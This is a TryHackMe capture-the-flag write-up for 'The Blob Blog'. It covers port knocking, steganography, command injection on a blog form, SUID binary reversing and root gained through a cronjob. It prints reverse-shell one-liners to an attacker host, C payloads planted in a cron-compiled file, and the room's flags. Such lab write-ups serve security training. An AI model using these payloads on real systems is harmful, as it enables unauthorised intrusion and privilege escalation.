---
tags:
  - CTF
  - TryHackMe
  - writeup
  - binary-reversing
  - brainfuck
  - command-injection
  - cronjob
  - encoding
  - ghidra
  - include
  - linux
  - port-knocking
  - privesc
  - steganography
  - suid
  - vigenere
  - encoding-chains
difficulty: Medium (closer to Hard)
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{C0NGR4t$_g3++ing_this_fur}
  user: THM{C0NGR4t$_g3++ing_this_fur}
  root: THM{G00D_J0B_G3++1NG+H3R3!}
---

# The Blob Blog — TryHackMe

## Room Info
- **Platform:** TryHackMe
- **Difficulty:** Medium (closer to Hard)
- **Category:** Port Knocking / Encoding Chains / Steganography / Command Injection / Binary Reversing / Cronjob
- **Link:** https://tryhackme.com/r/room/theblobblog
- **Creator:** bobloblaw321

---

## Summary

Multi-layered Linux box with an extensive encoding chain as the entry point. The default Apache page on port 80 hides two encoded comments: a base64 → Brainfuck string revealing a port knocking sequence (1, 3, 5), and a base58-encoded password for user `bob`. Port knocking opens FTP (21), a web server on port 445, and another on port 8080. FTP as bob contains a JPEG with steganography (steghide, passphrase `p@55w0rd`) that yields Vigenere-encrypted blog credentials and a hidden web path. The Vigenere key is found on port 445 at `/bobs_safe_for_stuff`. The decrypted credentials access a blog at port 8080 with command injection via a review submission form. The reverse shell lands as `www-data`. Lateral movement to `bobloblaw` uses a SUID binary (`blogFeedback`) that requires reverse engineering with Ghidra to determine the correct 6 numeric arguments (descending from 6 to 1). Root is via a cronjob that compiles and executes a C source file (`boring_file.c`) owned by bobloblaw, allowing code injection.

---

## Flags

| Question | Answer |
|----------|--------|
| User Flag | `THM{C0NGR4t$_g3++ing_this_fur}` |
| Root Flag | `THM{G00D_J0B_G3++1NG+H3R3!}` |

---

## Enumeration

### Initial Port Scan

```bash
nmap -sC -sV -p- <TARGET_IP>
```

```
22/tcp open  ssh     OpenSSH
80/tcp open  http    Apache httpd 2.4.7 (Ubuntu)
```

Only SSH and HTTP initially visible.

> [!warning] Deceptive Initial Scan
> Only 2 ports visible initially. Three more services (FTP, two HTTP) are hidden behind port knocking. If you skip the HTML source comments on port 80, you will miss the knock sequence entirely.

### Port 80 -- Hidden Encoded Data

The default Apache page contains two HTML comments in the source:

**Comment 1 (top of page):** Base64-encoded string → decodes to Brainfuck → decodes to:
```
When I was a kid, my friends and I would always knock on 3 of our neighbors doors.
Always houses 1, then 3, then 5!
```

This is the **port knocking sequence**: 1, 3, 5.

**Comment 2 (bottom of page):** Base58-encoded string → decodes to Bob's password (used for FTP).

```
Dang it Bob, why do you always forget your password?
I'll encode for you here so nobody else can figure out what it is: <base58_string>
```

### Port Knocking

```bash
knock <TARGET_IP> 1 3 5
# or
nmap -Pn --host-timeout 100 --max-retries 0 -p 1 <TARGET_IP>
nmap -Pn --host-timeout 100 --max-retries 0 -p 3 <TARGET_IP>
nmap -Pn --host-timeout 100 --max-retries 0 -p 5 <TARGET_IP>
```

Rescan after knocking:

```
21/tcp   open  ftp    vsFTPd 3.0.2
22/tcp   open  ssh    OpenSSH
80/tcp   open  http   Apache (default page)
445/tcp  open  http   Apache (second web server)
8080/tcp open  http   Apache (blog application)
```

Three new ports revealed: FTP (21), HTTP (445), HTTP (8080).

---

## FTP + Steganography

### FTP as Bob

```bash
ftp <TARGET_IP>
# Login: bob / <decoded_base58_password>
```

Navigate to `ftp/files/` and download `cool.jpeg`.

### Steghide Extraction

```bash
steghide extract -sf cool.jpeg -p "p@55w0rd"
# or
stegseek -sf cool.jpeg -wl /usr/share/wordlists/rockyou.txt
```

> [!note] Steghide Passphrase
> The passphrase `p@55w0rd` is found in a source code comment on port 445's default Apache page.

Extracted file contains Vigenere-encrypted credentials and a hidden path: `/bobs_safe_for_stuff`

### Vigenere Decryption

Access `http://<TARGET_IP>:445/bobs_safe_for_stuff` to find the Vigenere key: `youmayenter`

Decrypt the credentials from the steghide output using the Vigenere key (CyberChef or dcode.fr). This yields the blog login credentials.

---

## Port 8080 -- Blog Command Injection

### Authentication

Browse to `http://<TARGET_IP>:8080/login` and enter the decrypted blog credentials.

### Command Injection via Review Form

The blog has a review submission form. Input is passed to a system command on the backend. Submitted reviews appear at `/review`.

**Test RCE:**
```
ls
```

Navigate to `/review` to see the output. Commands execute as `www-data`.

### Reverse Shell

Submit via the review form:
```bash
bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1'
```

Or:
```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ATTACKER_IP> 4444 >/tmp/f
```

```
www-data@bobloblaw-internal:~$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Stabilize the shell:
```bash
python -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm-256color
# Ctrl+Z
stty raw -echo; fg
```

---

## Lateral Movement -- www-data → bobloblaw (SUID Binary Reversing)

### Discovery

```bash
find / -perm -u=s 2>/dev/null
```

`/usr/bin/blogFeedback` is a non-standard SUID binary owned by user `bobloblaw` (UID 1000). Running it outputs "Order my blogs!" and exits.

### Ghidra Analysis

Transfer the binary to the attacker machine and analyze with Ghidra. The decompiled main function reveals:

- Expects **6 numeric arguments**
- Loops 7 times, comparing each argument against a counter
- Arguments must be in **descending order** (6, 5, 4, 3, 2, 1)
- On success, executes `/bin/sh` with UID/GID set to 1000 (bobloblaw)

### Exploitation

```bash
/usr/bin/blogFeedback 6 5 4 3 2 1
```

```
bobloblaw@bobloblaw-internal:~$ id
uid=1000(bobloblaw) gid=1000(bobloblaw) groups=1000(bobloblaw)
```

### User Flag

```bash
cat /home/bobloblaw/Desktop/user.txt
# THM{C0NGR4t$_g3++ing_this_fur}
```

---

## Privilege Escalation -- Cronjob C Source Code Injection

### Cronjob Discovery

LinPEAS or manual crontab inspection reveals a root cronjob that:

1. Compiles `/home/bobloblaw/Documents/.boring_file.c` with gcc
2. Outputs the binary to `/home/bobloblaw/Documents/.also_boring/.still_boring`
3. Sets executable permissions
4. Runs the compiled binary as root

### Exploitation

Since bobloblaw owns `.boring_file.c`, replace its contents with a reverse shell or SUID payload:

**Option A: SUID bash**
```bash
cat > /home/bobloblaw/Documents/.boring_file.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
int main() {
    system("cp /bin/bash /tmp/rootbash; chmod +xs /tmp/rootbash");
    return 0;
}
EOF
```

Wait ~60 seconds for the cronjob, then:
```bash
/tmp/rootbash -p
```

**Option B: Reverse shell**
```bash
cat > /home/bobloblaw/Documents/.boring_file.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
int main() {
    system("bash -i >& /dev/tcp/<ATTACKER_IP>/5555 0>&1");
    return 0;
}
EOF
```

```
root@bobloblaw-internal:~# id
uid=0(root) gid=0(root) groups=0(root)
```

### Root Flag

```bash
cat /root/root.txt
# THM{G00D_J0B_G3++1NG+H3R3!}
```

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| SSH with bob's password directly | SSH doesn't accept password auth initially; port knocking required first |
| Gobuster on port 80 before knocking | No directories beyond the default Apache page |
| SSH private key from port 445 `/user` | Key format is invalid/corrupted, likely a rabbit hole |
| Standard steganography without passphrase | steghide requires the `p@55w0rd` passphrase found in port 445 source |
| Running blogFeedback without arguments | Just prints "Order my blogs!" and exits |
| Running blogFeedback with random numbers | Must be specifically 6 5 4 3 2 1 (descending, each less than 7) |

---

## Bad Habits This Room Catches

> [!danger] **View Source on Every HTTP Port — Not Just Port 80**
> The entry point is two HTML comments hidden in the default Apache page source. One decodes through base64 → Brainfuck to reveal the port knock sequence, the other is base58-encoded with Bob's password. After port knocking opens three more services, port 445 has its own source comment with the steghide passphrase. If you treat web enumeration as "gobuster and move on," you miss the entire attack chain. View source on every HTTP response, every port, every page.

> [!danger] **`find / -perm -u=s 2>/dev/null` — Check for Non-Standard SUID Binaries**
> The lateral movement from `www-data` to `bobloblaw` is through `/usr/bin/blogFeedback`, a custom SUID binary. Standard SUID enumeration finds it, but many beginners don't know what to do next when the binary isn't in GTFOBins. The habit to build: when you find an unknown SUID binary, transfer it to your attacker machine and open it in Ghidra. The answers are in the disassembly.

> [!danger] **Check Cronjobs That Compile and Execute Code You Own**
> Root runs a cronjob that `gcc`-compiles `/home/bobloblaw/Documents/.boring_file.c` and executes the result. If you don't enumerate cronjobs (`cat /etc/crontab`, `ls /etc/cron.d/`, LinPEAS), you miss that root is literally compiling and running *your* code every minute. Any C payload you write into that file becomes a root shell.

---

## Don't Walk Into This

> [!warning] **Running steghide Without a Passphrase**
> The JPEG from FTP contains Vigenere-encrypted data, but `steghide extract -sf cool.jpeg` fails without a passphrase. The instinct is to try `stegseek` with rockyou or assume the image is a dead end. The passphrase (`p@55w0rd`) is in a source comment on port 445 — a completely different service. When steghide asks for a passphrase, the answer is elsewhere on the box, not in a wordlist.

> [!warning] **Running blogFeedback With Random Arguments**
> The SUID binary prints "Order my blogs!" and exits. The instinct is to try common patterns (single arguments, strings, "admin"). But Ghidra reveals it expects exactly 6 numeric arguments in descending order (6 5 4 3 2 1). Guessing will never work — the solution space is too large. When a binary has opaque behavior, reverse it first.

> [!warning] **Trying SSH Before Port Knocking Is Complete**
> Bob's password is found early (base58 decode from port 80), and the instinct is to try SSH immediately. But SSH won't work until port knocking opens the additional services. The decoded message literally says "knock on doors 1, 3, 5." Read and decode everything before acting on partial information.

---

## Key Lessons

> [!tip] Multi-Layer Encoding Chains
> Base64 → Brainfuck is not a common combination but demonstrates that encoded data may need multiple decoding passes. Always try decoding the output of each step. CyberChef's "Magic" recipe can auto-detect some of these chains.

> [!tip] Port Knocking Opens Hidden Services
> When a decoded message references "knocking" with specific numbers, use the `knock` utility or sequential nmap probes to trigger port knocking daemons. Always rescan after knocking to discover newly opened ports.

> [!tip] Source Code Comments on Multiple Ports
> Each web server (80, 445, 8080) had different comments hidden in its source. Enumerate every HTTP port's source code independently. Don't assume the same content is served everywhere.

> [!tip] SUID Binary Reversing with Ghidra
> When a non-standard SUID binary exists, transfer it to your machine and reverse it with Ghidra. Understanding the expected input format (6 descending integers in this case) is the difference between a dead end and a shell.

> [!tip] Cronjob Compiles and Executes Your Code
> When a root cronjob compiles a C source file you own, you have arbitrary code execution as root. Replace the source with any payload (SUID bash, reverse shell, sudoers modification) and wait for the next cron cycle.

> [!tip] Steganography with Known Passphrases
> If steghide fails without a passphrase, look for passphrases in other parts of the box (web comments, FTP files, notes). `stegseek` can also brute-force steghide passphrases against rockyou quickly.

---


---

## Lessons Learned

**Rabbit holes are part of the process** — documenting what didn't work is as valuable as what did.

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

**SSH key hygiene** — private keys with weak permissions or left in accessible locations enable lateral movement.

## Tools Used

- `nmap`, `gobuster`
- `knock` / sequential nmap (port knocking)
- CyberChef (base64, base58, Brainfuck, Vigenere)
- `ftp` (file retrieval)
- `steghide` / `stegseek` (JPEG steganography)
- `nc` (reverse shell listener)
- Ghidra (binary analysis of blogFeedback)
- LinPEAS (cronjob discovery)

---

## Tags

#ctf #thm #tryhackme #port-knocking #brainfuck #steganography #vigenere #command-injection #suid #binary-reversing #ghidra #cronjob #privesc #linux #encoding

---

*TryHackMe — The Blob Blog | Pwned*
